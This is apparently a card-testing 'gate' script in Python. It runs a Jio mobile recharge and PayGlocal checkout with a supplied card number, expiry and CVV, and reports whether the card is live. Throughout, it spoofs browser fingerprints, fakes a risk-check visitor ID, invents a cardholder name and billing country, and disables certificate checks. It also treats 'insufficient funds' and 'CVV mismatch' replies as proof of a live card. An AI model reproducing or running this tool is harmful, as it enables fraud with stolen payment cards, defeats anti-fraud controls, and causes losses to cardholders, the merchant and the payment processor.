#!/usr/bin/env python3
"""
PAYGLOCAL v10.0 — All fixes
- robust iter_plans (nested + top-level + data.plans)
- find_plan fallback (exact / >= / cheapest)
- plan_select debug keys
- session-aware declined
- requests-only, Termux compatible
"""
from __future__ import annotations

import os
import re
import sys
import time
import json
import random
import argparse
from dataclasses import dataclass, field
from typing import Any, Optional

try:
    import requests
except ImportError:
    print(json.dumps({"ok": False, "error": "pip3 install requests"}))
    sys.exit(1)

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


GATE_NAME       = "PAYGLOCAL"
DEFAULT_NUMBER  = os.environ.get("PAYGLOCAL_NUMBER", "9242899256")
PLAN_AMOUNT_INR = float(os.environ.get("PAYGLOCAL_AMOUNT_INR", "100"))
PLAN_AMOUNT_USD = float(os.environ.get("PAYGLOCAL_AMOUNT_USD", "0.10"))
TIMEOUT_WARM   = 30
TIMEOUT_API    = 25
TIMEOUT_CHARGE = 45

VERBOSE = False
QUIET   = False

PG_ENDPOINTS = [
    {"name": "payglocal-ipay-com",
     "url": "https://api.payglocal.com/gl/v2/payments/dc/ipay",
     "origin": "https://api.payglocal.com", "send_token": True},
    {"name": "payglocal-ipay-in",
     "url": "https://api.payglocal.in/gl/v2/payments/dc/ipay",
     "origin": "https://api.payglocal.in", "send_token": True},
]


class C:
    R = "\033[0m"; D = "\033[2m"


def log(stage: str, ok: bool, elapsed: float, msg: str = ""):
    if not VERBOSE or QUIET:
        return
    icon = "✅" if ok else "❌"
    tail = f"  {C.D}{msg}{C.R}" if msg else ""
    print(f"   {icon}  {stage:<32} {C.D}[{elapsed:5.2f}s]{C.R}{tail}", flush=True)


class FlowError(Exception):
    def __init__(self, stage: str, msg: str, payload: Any = None):
        super().__init__(msg)
        self.stage = stage
        self.msg = msg
        self.payload = payload


class CardDeclined(Exception):
    def __init__(self, stage: str, msg: str, payload: Any = None):
        super().__init__(msg)
        self.stage = stage
        self.msg = msg
        self.payload = payload


@dataclass
class Card:
    number: str
    month: str
    year: str
    cvv: str
    holder: str = "matt henry"

    @classmethod
    def parse(cls, raw: str, holder: str = "matt henry") -> "Card":
        parts = (raw or "").strip().split("|")
        if len(parts) != 4:
            raise ValueError("format: NUMBER|MM|YY|CVV")
        n, mm, yy, cvv = parts
        n = re.sub(r"\D", "", n)
        if not (15 <= len(n) <= 19) or not n.isdigit():
            raise ValueError("card number malformed")
        if not mm.isdigit() or not (1 <= int(mm) <= 12):
            raise ValueError("card month invalid")
        if not yy.isdigit():
            raise ValueError("card year invalid")
        if len(yy) == 2:
            yy = "20" + yy
        if not cvv.isdigit() or len(cvv) not in (3, 4):
            raise ValueError("cvv invalid")
        return cls(n, mm.zfill(2), yy, cvv, holder)

    def masked(self) -> str:
        if len(self.number) < 10:
            return "*" * len(self.number)
        return f"{self.number[:6]}{'*' * (len(self.number) - 10)}{self.number[-4:]}"


PROFILES = [
    {"ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
     "ch": '"Google Chrome";v="131", "Not_A Brand";v="8", "Chromium";v="131"',
     "plat": '"Windows"', "mob": "?0"},
    {"ua": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
     "ch": '"Google Chrome";v="124", "Not_A Brand";v="8", "Chromium";v="124"',
     "plat": '"macOS"', "mob": "?0"},
]
SCREENS = [{"h": 1080, "w": 1920, "depth": 24},
           {"h": 900, "w": 1440, "depth": 30}]
LANGS = ["en-IN,en;q=0.9,en-US;q=0.8", "en-US,en;q=0.9"]


def _ts() -> str:
    return str(int(time.time() * 1000))


@dataclass
class Flow:
    profile: dict = field(default_factory=lambda: random.choice(PROFILES))
    screen: dict = field(default_factory=lambda: random.choice(SCREENS))
    lang: str = field(default_factory=lambda: random.choice(LANGS))
    session: Optional[requests.Session] = None
    plans: Optional[dict] = None

    def hj(self, ref, ct=None, origin=None, extra=None):
        h = {"Accept-Language": self.lang, "Cache-Control": "no-cache",
             "Connection": "keep-alive", "Pragma": "no-cache",
             "Referer": ref, "User-Agent": self.profile["ua"],
             "sec-ch-ua": self.profile["ch"], "sec-ch-ua-mobile": self.profile["mob"],
             "sec-ch-ua-platform": self.profile["plat"]}
        if ct: h["Content-Type"] = ct
        if origin: h["Origin"] = origin
        if extra: h.update(extra)
        return h

    def hp(self, ref, ct=None, origin=None, extra=None):
        h = {"Accept": "application/json, text/plain, */*",
             "Accept-Language": self.lang, "Cache-Control": "no-cache",
             "Pragma": "no-cache", "Referer": ref,
             "User-Agent": self.profile["ua"],
             "sec-ch-ua": self.profile["ch"], "sec-ch-ua-mobile": self.profile["mob"],
             "sec-ch-ua-platform": self.profile["plat"],
             "Sec-Fetch-Dest": "empty", "Sec-Fetch-Mode": "cors",
             "Sec-Fetch-Site": "same-origin", "x-request-time": _ts()}
        if ct: h["Content-Type"] = ct
        if origin: h["Origin"] = origin
        if extra: h.update(extra)
        return h


class Timer:
    def __init__(self):
        self.start = time.time()
        self.stages: dict[str, float] = {}

    def mark(self, name: str, ok: bool = True, msg: str = ""):
        elapsed = time.time() - self.start
        self.stages[name] = round(elapsed, 2)
        log(name, ok, elapsed, msg)


def extract_status_error(resp: dict) -> tuple[str, str]:
    if not isinstance(resp, dict):
        return "", ""
    st = str(resp.get("status") or "").upper().strip()
    rs = str(resp.get("reasonCode") or resp.get("reason") or "").strip()
    return st, rs


def extract_callback_token_valid(resp: dict) -> Optional[str]:
    if not isinstance(resp, dict):
        return None
    outer_status, _ = extract_status_error(resp)
    if outer_status not in ("", "SUCCESS", "CREATED", "OK", "PROCESSING",
                            "INPROGRESS", "PENDING", "REDIRECT"):
        return None

    def _walk(node):
        if isinstance(node, dict):
            if "Merchant_callback" in node:
                cb = node["Merchant_callback"]
                if isinstance(cb, dict):
                    pl = cb.get("payload")
                    if isinstance(pl, dict):
                        tok = pl.get("xglToken")
                        if isinstance(tok, str) and len(tok) > 30:
                            return tok
            for v in node.values():
                got = _walk(v)
                if got:
                    return got
        elif isinstance(node, list):
            for v in node:
                got = _walk(v)
                if got:
                    return got
        return None
    return _walk(resp)


def iter_plans(pj: dict):
    """Robust plan iterator — handles nested, top-level, and data.plans."""
    if not isinstance(pj, dict):
        return
    # Standard: planCategories → subCategories → plans
    for cat in pj.get("planCategories") or []:
        if not isinstance(cat, dict):
            continue
        for sub in cat.get("subCategories") or []:
            if not isinstance(sub, dict):
                continue
            for plan in sub.get("plans") or []:
                if isinstance(plan, dict) and plan.get("key"):
                    yield {"key": plan["key"],
                           "amount": float(plan.get("amount") or 0),
                           "name": plan.get("name") or plan.get("planName") or ""}
    # Top-level plans
    for plan in pj.get("plans") or []:
        if isinstance(plan, dict) and plan.get("key"):
            yield {"key": plan["key"],
                   "amount": float(plan.get("amount") or 0),
                   "name": plan.get("name") or plan.get("planName") or ""}
    # data.plans fallback
    data = pj.get("data")
    if isinstance(data, dict):
        for plan in data.get("plans") or []:
            if isinstance(plan, dict) and plan.get("key"):
                yield {"key": plan["key"],
                       "amount": float(plan.get("amount") or 0),
                       "name": plan.get("name") or plan.get("planName") or ""}


def find_plan(pj: dict, amount: float):
    """Find plan: exact → closest >= → cheapest (fallback)."""
    plans = list(iter_plans(pj))
    if not plans:
        return None
    # 1. Exact
    for p in plans:
        if abs(p["amount"] - amount) < 0.01:
            return p
    # 2. Closest >= amount
    candidates = [p for p in plans if p["amount"] >= amount]
    if candidates:
        candidates.sort(key=lambda x: x["amount"])
        return candidates[0]
    # 3. Cheapest (agar sab amount se kam)
    plans.sort(key=lambda x: x["amount"])
    return plans[0]


def warm(f: Flow, t: Timer):
    try:
        f.session.get("https://www.jio.com/",
            headers={"Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                     "Accept-Language": f.lang, "Upgrade-Insecure-Requests": "1",
                     "User-Agent": f.profile["ua"], "sec-ch-ua": f.profile["ch"],
                     "sec-ch-ua-mobile": f.profile["mob"],
                     "sec-ch-ua-platform": f.profile["plat"]},
            verify=False, timeout=TIMEOUT_WARM)
        t.mark("warm")
    except Exception as e:
        t.mark("warm", False, str(e)[:40])
        raise FlowError("warm", f"session warm failed: {e}")


def lookup_and_plans(f: Flow, number: str, t: Timer) -> str:
    try:
        r = f.session.get(
            f"https://www.jio.com/api/jio-recharge-service/recharge/mobility/number/{number}",
            headers=f.hj("https://www.jio.com/", extra={
                "Accept": "application/json, text/plain, */*",
                "Sec-Fetch-Dest": "empty", "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Site": "same-origin"}), verify=False, timeout=TIMEOUT_API)
        lookup = r.json()
        if lookup.get("errorMessage") == "NOT_SUBSCRIBED_USER":
            raise FlowError("lookup", "number not subscribed")
        t.mark("lookup")
    except FlowError:
        raise
    except Exception as e:
        t.mark("lookup", False, str(e)[:40])
        raise FlowError("lookup", str(e))

    primary = lookup.get("primaryService") or {}
    billing_type = lookup.get("billingType") or primary.get("billingType") or "PREPAID"
    next_value = lookup.get("nextPage") or billing_type

    try:
        f.session.get("https://www.jio.com/selfcare/recharge/mobility/plans/",
            params={"serviceType": "mobility", "serviceId": number,
                    "next": next_value, "billingType": billing_type,
                    "entrysource": "Widget"},
            headers=f.hj("https://www.jio.com/", extra={
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Sec-Fetch-Dest": "document", "Sec-Fetch-Mode": "navigate",
                "Sec-Fetch-Site": "same-origin", "Sec-Fetch-User": "?1",
                "Upgrade-Insecure-Requests": "1"}), verify=False, timeout=TIMEOUT_API)
    except Exception as e:
        t.mark("plans_page", False, str(e)[:40])
        raise FlowError("plans_page", str(e))

    plans_ref = (f"https://www.jio.com/selfcare/recharge/mobility/plans/"
                 f"?serviceType=mobility&serviceId={number}&next={next_value}"
                 f"&billingType={billing_type}&entrysource=Widget")

    try:
        r = f.session.get(
            f"https://www.jio.com/api/jio-recharge-service/recharge/plans/serviceId/{number}",
            headers=f.hj(plans_ref, extra={
                "Accept": "*/*", "Sec-Fetch-Dest": "empty",
                "Sec-Fetch-Mode": "cors", "Sec-Fetch-Site": "same-origin"}),
            verify=False, timeout=TIMEOUT_API)
        f.plans = r.json()
        if VERBOSE and not QUIET:
            cnt = len(list(iter_plans(f.plans))) if isinstance(f.plans, dict) else 0
            print(f"   ⚠  plans loaded: {cnt} plans", file=sys.stderr, flush=True)
        t.mark("plans")
    except Exception as e:
        t.mark("plans", False, str(e)[:40])
        raise FlowError("plans_json", str(e))
    return plans_ref


def checkout(f: Flow, plans_ref: str, number: str, plan_key: str, t: Timer):
    try:
        r = f.session.post("https://www.jio.com/api/jio-recharge-service/recharge/buy",
            headers=f.hj(plans_ref, ct="application/json",
                         origin="https://www.jio.com",
                         extra={"Accept": "*/*", "Sec-Fetch-Dest": "empty",
                                "Sec-Fetch-Mode": "cors",
                                "Sec-Fetch-Site": "same-origin"}),
            json={"planKey": plan_key, "selectedService": number},
            verify=False, timeout=TIMEOUT_API)
        if r.status_code != 200:
            raise FlowError("checkout", f"HTTP {r.status_code}")
        t.mark("checkout")
    except FlowError:
        raise
    except Exception as e:
        t.mark("checkout", False, str(e)[:40])
        raise FlowError("checkout", str(e))


def pay(f: Flow, plans_ref: str, number: str, plan_key: str, t: Timer) -> str:
    try:
        r = f.session.post("https://www.jio.com/api/jio-recharge-service/recharge/pay",
            headers=f.hj(plans_ref, ct="application/json",
                         origin="https://www.jio.com",
                         extra={"Accept": "*/*", "Sec-Fetch-Dest": "empty",
                                "Sec-Fetch-Mode": "cors",
                                "Sec-Fetch-Site": "same-origin"}),
            json={"addonPlanKeys": [], "flexiTopupFlow": False,
                  "servicePlanList": [{"planKey": plan_key, "quantity": 1,
                                       "serviceId": number}]},
            verify=False, timeout=TIMEOUT_API)
        url = r.json().get("paymentURL",
                           "https://www.jio.com/api/jio-common-servlet/jiocommon/redirect")
        t.mark("pay")
        return url
    except Exception as e:
        t.mark("pay", False, str(e)[:40])
        raise FlowError("pay", str(e))


def redirect(f: Flow, payment_url: str, plans_ref: str, t: Timer):
    try:
        r = f.session.get(payment_url,
            headers=f.hj(plans_ref, extra={
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Sec-Fetch-Dest": "document", "Sec-Fetch-Mode": "navigate",
                "Sec-Fetch-Site": "same-origin", "Sec-Fetch-User": "?1",
                "Upgrade-Insecure-Requests": "1"}),
            allow_redirects=True, verify=False, timeout=TIMEOUT_API)
        fa = re.search(r"action='([^']+)'", r.text)
        fi = re.findall(r"name='([^']+)'\s+value='([^']*)'", r.text)
        form_url = fa.group(1) if fa else "https://pay.jio.com/jiopg/v1/payment-options"
        form_data = {k: v for k, v in fi}
        t.mark("redirect")
        return form_url, form_data
    except Exception as e:
        t.mark("redirect", False, str(e)[:40])
        raise FlowError("redirect", str(e))


def pay_portal(f: Flow, form_url: str, form_data: dict, t: Timer) -> str:
    try:
        r = f.session.post(form_url,
            headers=f.hj("https://www.jio.com/",
                         ct="application/x-www-form-urlencoded",
                         origin="https://www.jio.com",
                         extra={"Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                                "Sec-Fetch-Dest": "document", "Sec-Fetch-Mode": "navigate",
                                "Sec-Fetch-Site": "cross-site", "Sec-Fetch-User": "?1",
                                "Upgrade-Insecure-Requests": "1"}),
            data=form_data, allow_redirects=True, verify=False, timeout=TIMEOUT_API)
        t.mark("pay_portal")
        return r.url
    except Exception as e:
        t.mark("pay_portal", False, str(e)[:40])
        raise FlowError("pay_portal", str(e))


def authorize(f: Flow, pay_ref: str, card: Card, t: Timer) -> str:
    try:
        r = f.session.post("https://pay.jio.com/jiopg/v1/authorize-card-operation",
            headers=f.hj(pay_ref, ct="application/json",
                         origin="https://pay.jio.com",
                         extra={"Accept": "application/json",
                                "Sec-Fetch-Dest": "empty", "Sec-Fetch-Mode": "cors",
                                "Sec-Fetch-Site": "same-origin"}),
            json={"paymentMode": "CCDC", "cardPrefix": card.number[:6],
                  "isEMISelected": False, "viewOffer": False,
                  "skuCode": None, "copco": None, "isStoreCreditSelected": None},
            verify=False, timeout=TIMEOUT_API)
        tok = r.json().get("token", "")
        if not tok:
            raise FlowError("authorize", "no x-token")
        t.mark("authorize")
        return tok
    except FlowError:
        raise
    except Exception as e:
        t.mark("authorize", False, str(e)[:40])
        raise FlowError("authorize", str(e))


def confirm_card(f: Flow, pay_ref: str, x_token: str, card: Card, t: Timer) -> str:
    try:
        r = f.session.post("https://pay.jio.com/jpgpciapp/v1/on-ccdc-confirmation",
            headers=f.hj(pay_ref, ct="application/json",
                         origin="https://pay.jio.com",
                         extra={"Accept": "application/json",
                                "Sec-Fetch-Dest": "empty", "Sec-Fetch-Mode": "cors",
                                "Sec-Fetch-Site": "same-origin", "x-token": x_token}),
            json={"cvvNumber": card.cvv, "cashBackApplied": "N",
                  "isTrxnStatusCheckEnable": "N", "seqId": "", "ccRoutePg": "",
                  "customerCardTypeValue": "mastercard", "paymentMode": "CCDC",
                  "offerAppliedByCust": False, "viewOffer": False,
                  "cardType": "ic_mastercard", "cardNumber": card.number,
                  "cardTypeText": "MASTERCARD_CARD",
                  "expiryMonth": card.month, "expiryYear": card.year,
                  "cardHolderName": card.holder, "userCardSaveConsent": False,
                  "browserDetails": {"browserHeader": "application/json",
                                     "browserJavaEnabled": False,
                                     "browserJavascriptEnabled": True,
                                     "browserLanguage": f.lang.split(",")[0],
                                     "browserColorDepth": f.screen["depth"],
                                     "browserScreenHeight": f.screen["h"],
                                     "browserScreenWidth": f.screen["w"],
                                     "browserTz": -330,
                                     "browserUserAgent": f.profile["ua"]}},
            verify=False, timeout=TIMEOUT_API)
        d = r.json()
        if not d.get("status"):
            msg = d.get("message") or d.get("errorMessage") or "rejected"
            t.mark("ccdc_confirm", False, str(msg)[:40])
            raise CardDeclined("ccdc_confirm", msg, {"resp": d})
        html_form = d.get("htmlForm") or ""
        if not html_form.strip():
            t.mark("ccdc_confirm", False, "htmlForm empty")
            raise CardDeclined("ccdc_confirm",
                               f"htmlForm empty keys={list(d.keys())}",
                               {"resp": d})
        t.mark("ccdc_confirm")
        return html_form
    except CardDeclined:
        raise
    except FlowError:
        raise
    except Exception as e:
        t.mark("ccdc_confirm", False, str(e)[:40])
        raise FlowError("ccdc_confirm", str(e))


def bank_connect(f: Flow, pay_ref: str, html_form: str, t: Timer) -> tuple[str, dict]:
    raw = {}
    try:
        if not html_form or not html_form.strip():
            raise CardDeclined("bank_connect", "empty html_form")
        ea = re.search(r"action=['\"]([^'\"]+)['\"]", html_form)
        ei = re.findall(r"name=['\"]([^'\"]+)['\"]\s+value=['\"]([^'\"]*)['\"]", html_form)
        url = ea.group(1) if ea else ""
        data = {k: v for k, v in ei}
        raw = {"form_url": url[:200], "form_field_count": len(data)}
        if not url:
            raise CardDeclined("bank_connect",
                               f"form action missing: {html_form[:200]}",
                               {"html_form_head": html_form[:400]})
        r = f.session.post(url,
            headers=f.hj(pay_ref, ct="application/x-www-form-urlencoded",
                         origin="https://pay.jio.com",
                         extra={"Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                                "Sec-Fetch-Dest": "document", "Sec-Fetch-Mode": "navigate",
                                "Sec-Fetch-Site": "cross-site", "Sec-Fetch-User": "?1",
                                "Upgrade-Insecure-Requests": "1"}),
            data=data, allow_redirects=True, verify=False, timeout=TIMEOUT_API)
        final_url = r.url or ""
        body_text = r.text or ""
        raw["final_url"] = final_url[:200]
        raw["body_preview"] = body_text[:200].replace("\n", " ")
        raw["status_code"] = r.status_code

        if "/error" in final_url.lower() or "error=" in final_url.lower():
            from urllib.parse import urlparse, parse_qs, unquote
            parsed = urlparse(final_url)
            qs = parse_qs(parsed.query)
            err = unquote((qs.get("error") or [""])[0])
            err_desc = unquote((qs.get("error_desc") or [""])[0])
            low = (err + " " + err_desc).lower()
            if "less than the configured amount" in low:
                raise CardDeclined("bank_connect",
                                   "amount below gateway minimum",
                                   {"resp_url": final_url})
            raise CardDeclined("bank_connect",
                               f"gateway error: {err or 'unknown'} | {err_desc[:80]}",
                               {"resp_url": final_url})

        body_stripped = body_text.lstrip()
        if body_stripped.startswith("{"):
            try:
                body_json = json.loads(body_text)
            except Exception:
                body_json = None
            if isinstance(body_json, dict):
                st, rs = extract_status_error(body_json)
                raw["body_status"] = st
                raw["body_reason"] = rs
                if st in ("REQUEST_ERROR", "SYSTEM_ERROR", "FAILED", "ERROR"):
                    msg = body_json.get("message") or st
                    raise CardDeclined("bank_connect",
                                       f"bank session dead: {msg} ({rs})",
                                       {"body": body_json, "resp_url": final_url})
                if st in ("DECLINED", "ISSUER_DECLINE"):
                    msg = body_json.get("message") or "card declined at bank"
                    raise CardDeclined("bank_connect", msg, {"body": body_json})

        haystack = " ".join([final_url, body_text,
                             " ".join(f"{k}={v}" for k, v in (r.headers or {}).items())])
        for p in [r'x-gl-token=([^&\s"\'\\<>]+)',
                  r'x-gl-token["\']?\s*[:=]\s*["\']?([A-Za-z0-9_\-\.]+)',
                  r'glToken["\']?\s*[:=]\s*["\']?([A-Za-z0-9_\-\.]+)',
                  r'gl_token["\']?\s*[:=]\s*["\']?([A-Za-z0-9_\-\.]+)',
                  r'token=([A-Za-z0-9_\-\.]{20,})']:
            m = re.search(p, haystack)
            if m:
                t.mark("bank_connect")
                return m.group(1), raw

        raise CardDeclined("bank_connect",
                           f"gl_token missing url={final_url[:120]}",
                           {"html_form_head": html_form[:300], "resp_url": final_url})
    except CardDeclined:
        raise
    except FlowError:
        raise
    except Exception as e:
        t.mark("bank_connect", False, str(e)[:40])
        raise FlowError("bank_connect", str(e))


def pg_init(f: Flow, gl_token: str, gl_ref: str, t: Timer) -> dict:
    try:
        r = f.session.get("https://api.payglocal.com/gl/v2/payments/redirect/dc",
            params={"x-gl-token": gl_token},
            headers=f.hp(gl_ref, extra={
                "x-gl-current-host": "api.payglocal.com",
                "x-gl-gid": "gl_payflow-ui", "x-gl-pb-tag-id": "",
                "x-gl-previous-host": "https://pay.easebuzz.in/",
                "x-gl-referrer-mismatch": "false",
                "x-gl-trusted-referrer": "https://pay.easebuzz.in"}),
            verify=False, timeout=TIMEOUT_API)
        if r.status_code != 200:
            raise FlowError("pg_init", f"HTTP {r.status_code}")
        try:
            body = r.json()
        except Exception:
            body = {}
        if VERBOSE and not QUIET:
            print(f"   ⚠  pg_init: status={body.get('status','?')}",
                  file=sys.stderr, flush=True)
        t.mark("pg_init")
        return body if isinstance(body, dict) else {}
    except FlowError:
        raise
    except Exception as e:
        t.mark("pg_init", False, str(e)[:40])
        raise FlowError("pg_init", str(e))


def paynow(f: Flow, gl_token: str, gl_ref: str, t: Timer) -> dict:
    try:
        r = f.session.post("https://api.payglocal.com/gl/v2/payments/pd/paynow",
            params={"x-gl-token": gl_token},
            headers=f.hp(gl_ref, ct="application/json",
                         origin="https://api.payglocal.com"),
            json={"isEnc": "false", "payload": {
                "customerCurrency": "INR", "saveCurrencyPreference": False,
                "browserDetails": {"colorDepth": f.screen["depth"],
                                   "javaEnabled": False, "javaScripEnabled": True,
                                   "language": f.lang.split(",")[0],
                                   "screenHeight": f.screen["h"],
                                   "screenWidth": f.screen["w"], "timeZone": -330},
                "billingData": {"addressCountry": "FR"},
                "shippingData": {}, "agreedOnTnCs": True}},
            verify=False, timeout=TIMEOUT_API)
        if r.status_code != 200:
            raise FlowError("paynow", f"HTTP {r.status_code}")
        try:
            pn = r.json()
        except Exception:
            pn = {}
        if VERBOSE and not QUIET:
            print(f"   ⚠  paynow: status={pn.get('status','?')}",
                  file=sys.stderr, flush=True)
        t.mark("paynow")
        return pn if isinstance(pn, dict) else {}
    except FlowError:
        raise
    except Exception as e:
        t.mark("paynow", False, str(e)[:40])
        raise FlowError("paynow", str(e))


def risk_fp(f: Flow, gl_token: str, gl_ref: str, t: Timer) -> tuple[str, dict]:
    raw = {}
    try:
        r = f.session.post("https://api.payglocal.com/gl/v1/payments/risk/fp",
            params={"x-gl-token": gl_token},
            headers=f.hp(gl_ref, ct="application/json",
                         origin="https://api.payglocal.com"),
            json={"requestId": f"{_ts()}.{random.randint(100000,999999)}",
                  "visitorId": "Y8c4sEunqz0opl0b6YAd",
                  "visitorFound": True, "confidenceScore": 1},
            verify=False, timeout=TIMEOUT_API)
        try:
            body = r.json()
        except Exception:
            raw = {"_non_json": (r.text or "")[:300], "_status": r.status_code}
            t.mark("risk_fp", False, f"non-json HTTP {r.status_code}")
            return "", raw
        raw = body if isinstance(body, dict) else {"_body": str(body)[:400]}

        if not isinstance(body, dict):
            t.mark("risk_fp", False, f"non-dict {type(body).__name__}")
            return "", raw

        st, rs = extract_status_error(body)
        if st in ("REQUEST_ERROR", "SYSTEM_ERROR", "FAILED", "ERROR"):
            t.mark("risk_fp", False, f"session dead {st} {rs}")
            raw["_session_dead"] = True
            return "", raw

        kid = None
        data = body.get("data")
        if isinstance(data, dict):
            kid = data.get("kid")
        if not kid:
            kid = body.get("kid")
        if not kid:
            for k in ("result", "payload", "response"):
                v = body.get(k)
                if isinstance(v, dict):
                    kid = v.get("kid")
                    if kid:
                        break
        if kid:
            t.mark("risk_fp")
            return kid, raw
        t.mark("risk_fp", False, f"kid missing")
        return "", raw
    except Exception as e:
        t.mark("risk_fp", False, str(e)[:40])
        raw = {"_exception": str(e)[:200]}
        return "", raw


def _build_charge_payload(f: Flow, kid: str, card: Card) -> dict:
    payload = {
        "isEnc": "false",
        "payload": {
            "cardNumber": card.number,
            "expiryMonth": card.month,
            "expiryYear": card.year,
            "cvv": card.cvv,
            "cardHolderName": card.holder,
            "saveCard": False,
            "browserDetails": {
                "colorDepth": f.screen["depth"],
                "javaEnabled": False,
                "javaScriptEnabled": True,
                "language": f.lang.split(",")[0],
                "screenHeight": f.screen["h"],
                "screenWidth": f.screen["w"],
                "timeZone": -330,
                "userAgent": f.profile["ua"],
            },
        },
    }
    if kid and isinstance(kid, str) and len(kid) > 3:
        payload["kid"] = kid
    return payload


def charge(f: Flow, gl_token: str, gl_ref: str, kid: str, card: Card,
           t: Timer) -> tuple[dict, dict]:
    all_raw: dict = {"_attempts": []}
    current_token = gl_token
    current_ref = gl_ref
    current_kid = kid
    last_result: Optional[dict] = None

    for attempt_num in range(1, 3):
        for ep in PG_ENDPOINTS:
            payload = _build_charge_payload(f, current_kid, card)
            ep_name = ep["name"]
            try:
                time.sleep(random.uniform(0.4, 0.9))
                headers = f.hp(current_ref, ct="application/json", origin=ep["origin"])
                params = {"x-gl-token": current_token} if ep["send_token"] else None
                r = f.session.post(ep["url"], params=params, headers=headers,
                                   json=payload, verify=False, timeout=TIMEOUT_CHARGE)
                try:
                    result = r.json()
                except Exception:
                    raw = {"_endpoint": ep_name, "_status": r.status_code,
                           "_body": (r.text or "")[:400]}
                    all_raw["_attempts"].append(raw)
                    all_raw.update(raw)
                    t.mark(f"charge_{ep_name}", False, "non-json")
                    continue

                raw = {"_endpoint": ep_name, "_status": r.status_code,
                       **(result if isinstance(result, dict) else {"_body": str(result)[:400]})}
                all_raw["_attempts"].append(raw)
                all_raw.update(raw)

                if isinstance(result, dict):
                    st, rs = extract_status_error(result)

                    if r.status_code >= 400:
                        t.mark(f"charge_{ep_name}", False, f"HTTP {r.status_code} {rs}".strip())
                        cb = extract_callback_token_valid(result)
                        if cb and attempt_num < 2:
                            current_token = cb
                            current_ref = f"https://api.payglocal.com/gl/payflow-ui/?x-gl-token={cb}"
                            break
                        last_result = result
                        continue

                    if st and st not in ("REQUEST_ERROR", "SYSTEM_ERROR", "FAILED", "ERROR"):
                        t.mark(f"charge_{ep_name}")
                        result["_endpoint"] = ep_name
                        return result, all_raw

                    if st in ("REQUEST_ERROR", "SYSTEM_ERROR"):
                        t.mark(f"charge_{ep_name}", False, f"{st} {rs}".strip())
                        cb = extract_callback_token_valid(result)
                        if cb and attempt_num < 2:
                            current_token = cb
                            current_ref = f"https://api.payglocal.com/gl/payflow-ui/?x-gl-token={cb}"
                            break
                        last_result = result
                        continue

                    t.mark(f"charge_{ep_name}", False, "no status")
                    last_result = result
                    continue
                else:
                    t.mark(f"charge_{ep_name}", False, "non-dict")
                    continue
            except Exception as e:
                t.mark(f"charge_{ep_name}", False, str(e)[:40])
                all_raw["_attempts"].append({"_endpoint": ep_name, "_exception": str(e)[:200]})
                continue

    if last_result:
        return last_result, all_raw
    raise FlowError("charge",
                    "all endpoints/attempts failed",
                    {"raw": all_raw})


CHARGED_STATUSES = {"SUCCESS", "CAPTURED", "PAID", "SETTLED", "COMPLETED",
                    "AUTHORIZED_AND_CAPTURED", "PAYMENT_SUCCESSFUL"}
APPROVED_STATUSES = {"APPROVED", "AUTHORIZED", "AUTH_SUCCESS",
                     "PREAUTH_SUCCESS", "SENT_FOR_CAPTURE"}
PENDING_STATUSES = {"PENDING", "PROCESSING", "IN_PROGRESS", "WAITING"}
THREEDS_STATUSES = {"INPROGRESS", "REDIRECT", "CHALLENGE_REQUIRED",
                    "3DS_REQUIRED", "REQUIRES_ACTION", "STEP_UP_REQUIRED"}
DECLINED_STATUSES = {"DECLINED", "ISSUER_DECLINE", "FAILED", "REJECTED",
                     "DENIED", "CARD_DECLINED", "DO_NOT_HONOR",
                     "INSUFFICIENT_FUNDS", "INVALID_CARD", "EXPIRED_CARD",
                     "FRAUD", "BLOCKED", "GENERAL_DECLINE", "RISK_DECLINE"}


def classify_status(gw_status: str, gw_msg: str, reason: str, result: dict) -> dict:
    status_upper = (gw_status or "").strip().upper()
    msg_upper = (gw_msg or "").strip().upper()

    if status_upper in CHARGED_STATUSES:
        return {"outcome": "charged", "status_text": "CHARGED",
                "message": gw_msg or "Payment captured", "ok": True}
    if status_upper in APPROVED_STATUSES:
        return {"outcome": "approved", "status_text": "APPROVED",
                "message": gw_msg or "Card approved (live)", "ok": True}
    if status_upper in PENDING_STATUSES:
        return {"outcome": "pending", "status_text": "PENDING",
                "message": gw_msg or "Payment pending", "ok": False}
    if status_upper in THREEDS_STATUSES:
        step_up = None
        data = result.get("data") or {}
        su = data.get("Cardinal_StepUp") or {}
        if su.get("formUrl"):
            step_up = {"url": su.get("formUrl"),
                       "method": su.get("httpMethod", "POST"),
                       "access_token": (su.get("payload") or {}).get("accessToken", ""),
                       "gid": data.get("gid", "")}
        return {"outcome": "3ds_required", "status_text": "3DS_REQUIRED",
                "message": gw_msg or "3DS OTP required", "ok": False,
                "3ds": step_up}
    if status_upper in DECLINED_STATUSES:
        return {"outcome": "declined", "status_text": "DECLINED",
                "message": gw_msg or "Card declined", "ok": False}
    if status_upper in ("REQUEST_ERROR", "SYSTEM_ERROR"):
        return {"outcome": "declined", "status_text": "DECLINED",
                "message": gw_msg or "Bank rejected (card likely declined)",
                "ok": False}

    if "INSUFFICIENT" in msg_upper or "LOW FUNDS" in msg_upper:
        return {"outcome": "approved", "status_text": "APPROVED",
                "message": gw_msg or "Insufficient funds (live)", "ok": True}
    if "CVV" in msg_upper and ("INVALID" in msg_upper or "INCORRECT" in msg_upper):
        return {"outcome": "approved", "status_text": "APPROVED",
                "message": gw_msg or "CVV mismatch (live)", "ok": True}
    if any(x in msg_upper for x in ("DECLINE", "DENIED", "REJECT", "DO NOT HONOR")):
        return {"outcome": "declined", "status_text": "DECLINED",
                "message": gw_msg or "Card declined", "ok": False}
    if "APPROVE" in msg_upper or "SUCCESS" in msg_upper:
        return {"outcome": "approved", "status_text": "APPROVED",
                "message": gw_msg or "Approved", "ok": True}

    return {"outcome": "declined", "status_text": "UNKNOWN",
            "message": gw_msg or f"Unknown status: {status_upper or 'EMPTY'}",
            "ok": False}


